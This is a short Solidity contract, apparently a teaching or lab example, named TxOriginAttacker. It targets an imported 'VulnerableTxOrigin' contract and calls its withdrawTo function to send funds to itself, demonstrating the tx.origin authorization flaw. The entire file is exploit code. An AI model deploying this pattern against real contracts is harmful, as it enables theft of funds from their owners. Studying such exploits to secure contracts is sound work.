pragma solidity ^0.8.13;

import "./VulnerableTxOrigin.sol";

contract TxOriginAttacker {
    VulnerableTxOrigin public target;

    constructor(VulnerableTxOrigin _target) {
        target = _target;
    }

    function trickOwner() external {
        target.withdrawTo(payable(address(this)));
    }

    receive() external payable {}
}
